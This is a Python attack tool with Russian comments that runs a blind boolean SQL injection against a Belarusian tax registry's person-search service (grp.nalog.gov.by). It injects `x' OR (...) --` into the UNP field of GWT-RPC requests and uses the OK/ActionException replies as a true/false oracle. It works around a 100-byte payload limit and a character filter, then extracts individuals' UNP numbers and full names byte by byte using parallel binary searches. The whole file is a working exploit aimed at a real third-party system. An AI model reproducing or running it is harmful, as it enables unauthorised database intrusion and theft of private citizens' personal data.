"""Извлечение строк из реестра физлиц через слепой канал F-14.

Канал: 14-е значение DTO Search (УНП) → `unp = 'x' OR (<условие>) --`.
Оракул: //OK (истина) против //EX ActionException (ложь).

Ограничения канала, подтверждённые пробами:
  * полезная нагрузка ≤ 100 B — 101 B отбивается приложением до запроса к базе;
  * символы `<`, `>`, `||`, `;` режет фильтр приложения;
  * ROWNUM в области видимости внешнего запроса всегда равен 1 — адресовать
    строку по номеру нельзя, только по значениям её полей.

Адресация строки: условие вида `UNP = '190123456'` (УНП уникален) либо
интервальное `UNP BETWEEN '190123450' AND '190123459'`.

Модули:
    python3 rows.py oracle "<условие>"        — один замер (истина/ложь)
    python3 rows.py extract "<условие строки>" — поля строки (UNP, FULL_NAME)
    python3 rows.py length "<условие>" "<выражение>" — длина значения
"""
import http.client
import json
import os
import ssl
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import HOST, MODULE_BASE, PERMUTATION, UA, URL, build_frame  # noqa: E402

FIO = 'Тест Тест Тест'
MAX_PAYLOAD = 100

ALPHA_NAME = list('АБВГДЕЁЖЗИЙКЛМНОПРСТУФХЦЧШЩЪЫЬЭЮЯ- ')
ALPHA_DIGIT = list('0123456789')

STATS = {'requests': 0, 'seconds': 0.0}
_STATS_LOCK = threading.Lock()

HOOK = None

_LOCAL = threading.local()

# Кириллица в однобайтовой кодировке базы: А-Я = 192..223, а-я = 224..255,
# Ё/ё = 168/184, пробел = 32. Реестр хранит ФИО в обычном регистре,
# поэтому символ чаще строчный.
LOWER_BLOCK = (224, 255)
UPPER_BLOCK = (192, 223)
SPACE_CODE = 32

# Предохранитель двоичных поисков: больше шагов не делаем, чтобы ошибка
# в границах превратилась в неверный ответ, а не в бесконечный поток
# запросов к чужому сервису.
MAX_STEPS = 12


def post(frame, timeout=60):
    """Запрос с переиспользованием TLS-соединения внутри потока.

    Рукопожатие занимает заметную долю запроса, а канал упирается в число
    обращений, поэтому каждое рабочее соединение держится между запросами.
    """
    body = frame.encode('utf-8')
    headers = {
        'Content-Type': 'text/x-gwt-rpc; charset=UTF-8',
        'X-GWT-Module-Base': MODULE_BASE,
        'X-GWT-Permutation': PERMUTATION,
        'User-Agent': UA,
        'Referer': 'https://grp.nalog.gov.by/findPerson/',
        'Origin': 'https://grp.nalog.gov.by',
        'Content-Length': str(len(body)),
    }
    for attempt in (0, 1):
        conn = getattr(_LOCAL, 'conn', None)
        if conn is None:
            ctx = ssl.create_default_context()
            conn = http.client.HTTPSConnection(HOST, timeout=timeout, context=ctx)
            _LOCAL.conn = conn
        try:
            t0 = time.time()
            conn.request('POST', URL, body=body, headers=headers)
            resp = conn.getresponse()
            data = resp.read()
            elapsed = time.time() - t0
            if resp.will_close:
                _LOCAL.conn = None
                conn.close()
            return resp.status, data, elapsed
        except Exception:
            _LOCAL.conn = None
            try:
                conn.close()
            except Exception:
                pass
            if attempt:
                raise
    raise RuntimeError('недостижимо')


class Rejected(Exception):
    """Приложение отклонило полезную нагрузку (длина или спецсимволы)."""


def _payload(cond):
    return "x' OR (%s) --" % cond


def oracle_raw(cond, fio=FIO, timeout=60):
    """Один замер: True/False по виду ответа. Rejected — полезная нагрузка отбита."""
    payload = _payload(cond)
    size = len(payload.encode('utf-8'))
    if size > MAX_PAYLOAD:
        raise Rejected('полезная нагрузка %d B — лимит %d B' % (size, MAX_PAYLOAD))
    if HOOK is not None:
        HOOK()
    st, data, elapsed = post(build_frame(fio, payload), timeout=timeout)
    with _STATS_LOCK:
        STATS['requests'] += 1
        STATS['seconds'] += elapsed
    text = data.decode('utf8', 'replace')
    if st != 200:
        raise Rejected('HTTP %d' % st)
    if 'Использование спецсимволов' in text:
        raise Rejected('фильтр спецсимволов')
    if 'Возникли сложности' in text:
        raise Rejected('слишком длинная полезная нагрузка')
    if '//OK[' in text:
        return True, elapsed
    if 'ActionException' in text:
        return False, elapsed
    raise Rejected('неожиданный ответ: %s' % text[:120])


def oracle(cond, retries=2):
    """Оракул: истина/ложь. Повтор только при сетевом сбое запроса."""
    for attempt in range(retries + 1):
        try:
            ok, _elapsed = oracle_raw(cond)
        except Rejected:
            raise
        except Exception:
            if attempt == retries:
                raise
            time.sleep(1.0)
            continue
        return ok
    return False


def _in_list(values):
    return ','.join("'%s'" % v.replace("'", "''") for v in values)


def find_byte(expr, pos, prefix=''):
    """Байт символа в позиции pos выражения.

    База в однобайтовой кодировке (соответствия кириллицы), поэтому символ
    читается через ASCII() — это даёт и сам символ, и его регистр, и не
    требует угадывать алфавит.
    """
    def at_least(value):
        cond = '%sASCII(SUBSTR(%s,%d,1)) BETWEEN %d AND 255' % (
            (prefix + ' AND ') if prefix else '', expr, pos, value)
        return oracle(cond)

    if not at_least(1):
        return None
    lo, hi = 1, 255
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if at_least(mid):
            lo = mid
        else:
            hi = mid - 1
    return lo


def extract_bytes(expr, prefix='', maxlen=64, workers=8, pool=None):
    """Строка выражения: длина целиком, символы позиций параллельно.

    Готовый пул можно передать параметром pool — тогда позиции всех строк
    обслуживаются одними и теми же воркерами.
    """
    length = value_length(expr, prefix=prefix, hi=maxlen)
    if length <= 0:
        return ''
    positions = range(1, length + 1)
    if pool is None:
        with ThreadPoolExecutor(max_workers=workers) as own:
            raw = list(own.map(lambda p: find_byte(expr, p, prefix=prefix), positions))
    else:
        raw = list(pool.map(lambda p: find_byte(expr, p, prefix=prefix), positions))
    out = bytearray()
    for value in raw:
        if value is None:
            break
        out.append(value)
    return bytes(out).decode('cp1251', 'replace')


def fast_find_byte(expr, pos, prefix=''):
    """Байт символа в позиции pos: блок по регистру и поиск внутри блока.

    Полный поиск по 1..255 стоит 9 обращений (существование + 8 шагов).
    Здесь сначала проверяется блок строчных букв, потом прописных, потом
    пробел, а внутри блока значение ищется точно: 6 обращений для строчной
    буквы, 7 для прописной, 8 для пробела. Значение всегда достоверно —
    найденный байт равен байту в базе, а не «ближайшему кандидату».
    """
    def rng(lo, hi):
        cond = '%sASCII(SUBSTR(%s,%d,1)) BETWEEN %d AND %d' % (
            (prefix + ' AND ') if prefix else '', expr, pos, lo, hi)
        return oracle(cond)

    if rng(*LOWER_BLOCK):
        lo, hi = LOWER_BLOCK
    elif rng(*UPPER_BLOCK):
        lo, hi = UPPER_BLOCK
    elif rng(SPACE_CODE, SPACE_CODE):
        return SPACE_CODE
    else:
        # Редкие символы (Ё, дефис, цифры): полный поиск по байтам.
        lo, hi = 1, 255
    # Двоичный поиск по нижней границе: проверяем «байт не меньше mid».
    for _ in range(MAX_STEPS):
        if lo >= hi:
            break
        mid = (lo + hi + 1) // 2
        if rng(mid, hi):
            lo = mid
        else:
            hi = mid - 1
    return lo


def fast_value_length(expr, prefix='', hi=64, guess=(20, 34)):
    """Длина строки: диапазон-подсказка, затем двоичный поиск внутри.

    Подсказка (20..34) покрывает длины реальных ФИО, поэтому обычно хватает
    5 обращений вместо 7 (поиск по 1..64).
    """
    def rng(a, b):
        cond = '%sLENGTH(%s) BETWEEN %d AND %d' % (
            (prefix + ' AND ') if prefix else '', expr, a, b)
        return oracle(cond)

    if not rng(1, hi):
        return 0
    if rng(*guess):
        a, b = guess
    else:
        a, b = 1, hi
    # Двоичный поиск по нижней границе: проверяем «длина не меньше mid».
    for _ in range(MAX_STEPS):
        if a >= b:
            break
        mid = (a + b + 1) // 2
        if rng(mid, b):
            a = mid
        else:
            b = mid - 1
    return a


def fast_extract_bytes(expr, prefix='', maxlen=64, workers=8, pool=None):
    """Строка выражения: длина целиком, символы позиций параллельно."""
    length = fast_value_length(expr, prefix=prefix, hi=maxlen)
    if length <= 0:
        return ''
    positions = list(range(1, length + 1))
    if pool is None:
        with ThreadPoolExecutor(max_workers=workers) as own:
            raw = list(own.map(lambda p: fast_find_byte(expr, p, prefix=prefix), positions))
    else:
        raw = list(pool.map(lambda p: fast_find_byte(expr, p, prefix=prefix), positions))
    out = bytearray()
    for value in raw:
        if value is None:
            break
        out.append(value)
    return bytes(out).decode('cp1251', 'replace')


def find_char(expr, pos, alphabet, prefix='', group=12, workers=1):
    """Символ в позиции pos выражения: двоичный поиск списками кандидатов.

    Один запрос несёт log2(len(кандидатов)) бит, поэтому список кандидатов
    берётся максимально широким, сколько влезает в лимит полезной нагрузки.
    """
    def cond_for(subset):
        return '%sSUBSTR(%s,%d,1) IN (%s)' % (
            (prefix + ' AND ') if prefix else '', expr, pos, _in_list(subset))

    def probe(subset):
        return oracle(cond_for(subset))

    # Кандидатов столько, сколько влезает в 100 B полезной нагрузки.
    while group > 2 and len(_payload(cond_for(alphabet[:group]))) > MAX_PAYLOAD:
        group -= 1

    remaining = list(alphabet)
    while len(remaining) > 1:
        if len(remaining) <= group:
            # Весь остаток помещается в запрос — делим пополам.
            half = len(remaining) // 2
            if probe(remaining[:half]):
                remaining = remaining[:half]
            else:
                remaining = remaining[half:]
            continue
        chunk = remaining[:group]
        if probe(chunk):
            remaining = chunk
        else:
            remaining = remaining[group:]
    return remaining[0]


def value_length(expr, prefix='', hi=64):
    """Длина строкового выражения: двоичный поиск через LENGTH и BETWEEN.

    Предикат «длина не меньше mid» убывает по mid, поэтому при истине
    граница сдвигается вверх, при лжи — вниз. Верхняя граница диапазона
    проверяется отдельно, чтобы не искать в пустом интервале.
    """
    def at_least(value):
        cond = '%sLENGTH(%s) BETWEEN %d AND 999' % (
            (prefix + ' AND ') if prefix else '', expr, value)
        return oracle(cond)

    if not at_least(1):
        return 0
    top = hi if not at_least(hi + 1) else 999
    lo, high = 1, top
    while lo < high:
        mid = (lo + high + 1) // 2
        if at_least(mid):
            lo = mid
        else:
            high = mid - 1
    return lo


def extract_expr(expr, prefix='', alphabet=None, maxlen=64, group=12, workers=8):
    """Строка из выражения: позиции вытягиваются параллельно."""
    alphabet = alphabet or ALPHA_NAME
    length = value_length(expr, prefix=prefix, hi=maxlen)
    if length <= 0:
        return ''
    with ThreadPoolExecutor(max_workers=workers) as pool:
        chars = list(pool.map(
            lambda p: find_char(expr, p, alphabet, prefix=prefix, group=group),
            range(1, length + 1)))
    out = []
    for ch in chars:
        if ch is None:
            break
        out.append(ch)
    return ''.join(out)


def extract_row(rowcond, workers=8):
    """Поля строки по условию адресации: UNP и FULL_NAME."""
    result = {'cond': rowcond, 'at': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}
    with ThreadPoolExecutor(max_workers=workers) as pool:
        unp_future = pool.submit(
            extract_expr, 'UNP', prefix=rowcond, alphabet=ALPHA_DIGIT, group=5, workers=1)
        name_future = pool.submit(
            extract_bytes, 'FULL_NAME', prefix=rowcond, maxlen=64, workers=workers)
        result['unp'] = unp_future.result()
        result['full_name'] = name_future.result()
    return result


def cmd_oracle(cond):
    ok, elapsed = oracle_raw(cond)
    print('условие: %s' % cond)
    print('результат: %s  %.2fs' % ('ИСТИНА' if ok else 'ЛОЖЬ', elapsed))
    return ok


def cmd_bench(count=12, workers=6):
    """Пропускная способность канала: N запросов при W параллельных соединениях."""
    conds = ["ROWNUM=1 AND SUBSTR(FULL_NAME,%d,1) IN ('А','Б','В','Г','Д')" % (i % 20 + 1)
             for i in range(count)]
    t0 = time.time()
    with ThreadPoolExecutor(max_workers=workers) as pool:
        results = list(pool.map(lambda c: oracle(c), conds))
    wall = time.time() - t0
    print('запросов: %d  стенд: %.1fs  темп: %.2f req/s  истинных: %d' % (
        count, wall, count / wall if wall else 0, sum(1 for r in results if r)))
    print('ответов в секунду: %.2f' % (STATS['requests'] / STATS['seconds']))
    return wall


def cmd_extract(rowcond, out=None):
    row = extract_row(rowcond)
    text = json.dumps(row, ensure_ascii=False, indent=1)
    print(text)
    if out:
        with open(out, 'w', encoding='utf8') as fh:
            fh.write(text + '\n')
        print('записан', out)
    return row


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return
    cmd = sys.argv[1]
    if cmd == 'oracle':
        cmd_oracle(sys.argv[2] if len(sys.argv) > 2 else '(1=1)')
    elif cmd == 'extract':
        cmd_extract(sys.argv[2] if len(sys.argv) > 2 else 'ROWNUM=1',
                    sys.argv[3] if len(sys.argv) > 3 else None)
    elif cmd == 'bench':
        cmd_bench(int(sys.argv[2]) if len(sys.argv) > 2 else 12,
                  int(sys.argv[3]) if len(sys.argv) > 3 else 6)
    else:
        print(__doc__)


if __name__ == '__main__':
    main()
